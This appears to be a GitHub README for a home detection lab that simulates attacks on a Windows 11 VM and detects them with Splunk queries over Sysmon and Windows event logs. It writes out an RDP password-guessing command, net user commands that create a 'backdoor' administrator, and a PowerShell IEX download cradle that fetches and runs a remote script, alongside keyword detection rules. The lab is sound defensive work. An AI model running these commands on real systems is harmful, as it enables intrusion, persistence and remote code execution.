# Windows-detection-lab

A small home lab built to simulate common attacker behavior on a Windows endpoint and detect it using Sysmon + Windows Event Logs forwarded to Splunk.

This is a companion project to my [home SOC lab](https://github.com/kashishbisht188-lang/home-soc-lab) (Kali/Splunk vs Metasploitable2) and [PCAP incident investigation](https://github.com/kashishbisht188-lang/pcap-incident-investigation) — built to show detection engineering specifically on a Windows host.

## Architecture

- **Windows 11 VM** (`DESKTOP-P8DB5KJ`) — target machine, Sysmon installed (SwiftOnSecurity config), Splunk Universal Forwarder shipping Windows Security logs + Sysmon logs
- **Kali Linux VM** — attacker machine, running Splunk Enterprise (receives logs on :9997) and the actual attack tooling
- Both VMs on a **Host-only** VMware network, isolated from the internet
- Windows IP: `192.168.127.133` · Kali IP: `192.168.127.50`

![Windows IP config](screenshots/01-windows-ipconfig.png)
![Kali IP config](screenshots/02-kali-ip.png)
![Windows logs + Sysmon arriving in Splunk](screenshots/03-splunk-receiving-logs.png)

## Attacks Simulated

### 1. Password Brute Force (RDP)
**MITRE ATT&CK:** T1110.001 (Brute Force: Password Guessing), T1021.001 (Remote Services: RDP)

Simulated a password-guessing attack against RDP using a small password list, with the real password included as the final entry.
```
nxc rdp 192.168.127.133 -u kashish -p /home/kashish/passlist.txt
```

**Detection** — flags any source IP with 5+ failed logons (4625) in 5 minutes that also has a successful logon (4624) within 15 minutes of the start of that window. This suggests the password guessing worked, so it is a higher priority than failures alone.

```spl
index=* sourcetype=WinEventLog:Security EventCode=4625
| bin _time span=5m
| stats count as failures by _time Source_Network_Address
| where failures>=5
| rename _time as bucket_start, Source_Network_Address as ip
| eval bucket_end=bucket_start+900
| map search="search index=* sourcetype=WinEventLog:Security EventCode=4624 Source_Network_Address=\"$ip$\" earliest=$bucket_start$ latest=$bucket_end$ | stats count as successes | eval ip=\"$ip$\", bucket_start=$bucket_start$, failures=$failures$"
| eval bucket_start=strftime(bucket_start,"%Y-%m-%d %H:%M:%S")
| where successes>0
| table bucket_start ip failures successes
```

![Brute force detection](screenshots/04-attack1-bruteforce-detection.png)

**Note:** Hydra's RDP module failed to complete the handshake against this Windows 11 build regardless of settings (NLA on or off). NetExec (`nxc`) handled it cleanly — worth knowing that not every tool plays well with a modern RDP stack, and a failed tool isn't the same as a hardened target.

### 2. Malicious Local Admin Account (Persistence)
**MITRE ATT&CK:** T1136.001 (Create Account: Local Account), T1098.007 (Account Manipulation: Additional Local or Domain Groups)

Simulated an attacker who already has access creating a backdoor admin account for later re-entry:

```
net user backdoor P@ssw0rd123! /add
net localgroup administrators backdoor /add
```

**Detection** — correlates account creation (4720) with the same account being added to the local Administrators group (4732) moments later, using the shared Security ID to link the two events. A single 4732 alone doesn't name the added account (Windows logs it only by SID in that event), so this confirms identity:

```
spl
index=* sourcetype=WinEventLog:Security (EventCode=4732 Group_Name=Administrators) OR EventCode=4720
| table _time EventCode Account_Name Security_ID Group_Name
| sort _time
```

![Admin group addition detection](screenshots/05-attack2-admin-added-detection.png)

### 3. PowerShell Download Cradle
**MITRE ATT&CK:** T1059.001 (Command and Scripting Interpreter: PowerShell), T1105 (Ingress Tool Transfer)

Simulated a fileless malware delivery pattern — PowerShell pulling and executing a remote script directly in memory:

```
powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://192.168.127.50:8080/payload.ps1')"
```

**Detection** — catches the common building blocks of a download cradle (not just one exact phrase), since an attacker can reword the command:

```spl
index=* source="WinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1
(CommandLine="*DownloadString*" OR CommandLine="*IEX*" OR CommandLine="*Invoke-Expression*" OR CommandLine="*WebClient*")
| table _time CommandLine ParentImage
```

![PowerShell download cradle detection](screenshots/06-attack3-powershell-download-detection.png)

**Tuning note:** This detection is intentionally broad and will also fire on legitimate admin activity — e.g., scripts that use `Invoke-WebRequest` wrappers, update scripts pulling from internal package feeds, or DevOps tooling that uses `IEX` for remote config bootstrapping. In production, this needs an allowlist for known-good `ParentImage`/script-signing sources, or correlation with process reputation, before alerting on it directly.

## Findings & Recommendations

- All three attacks were detected using the Windows Security event log and Sysmon (installed and configured for this lab) — no additional detection agents were needed beyond the Universal Forwarder.
- The brute-force detection relies on a source-IP threshold rather than a known username, since a real attacker won't reuse the victim account's name — this generalizes to any targeted account.
- The persistence detection (4732 on Administrators) has effectively zero false-positive tolerance needed in a small environment; in a larger org this would need an allowlist for legitimate admin onboarding.
- The PowerShell detection is broad by design and needs production tuning against legitimate admin activity — see tuning note above for specifics.
- Recommendation: disable or tightly restrict RDP from untrusted networks, enforce account lockout after repeated failures, and alert on any Sysmon EventID 1 command line containing common fileless-execution keywords.
  
## Tools Used
Windows 11, Sysmon (SwiftOnSecurity config), Splunk Enterprise & Universal Forwarder, Kali Linux, NetExec, Hydra, Python http.server

## Key Takeaway
Detection logic matters more than the exploitation tool. Two different brute-force tools hit the same target with very different results — the detection search didn't care which one worked, because it was written around the *effect* (failed logons from one source) rather than a specific attack signature.
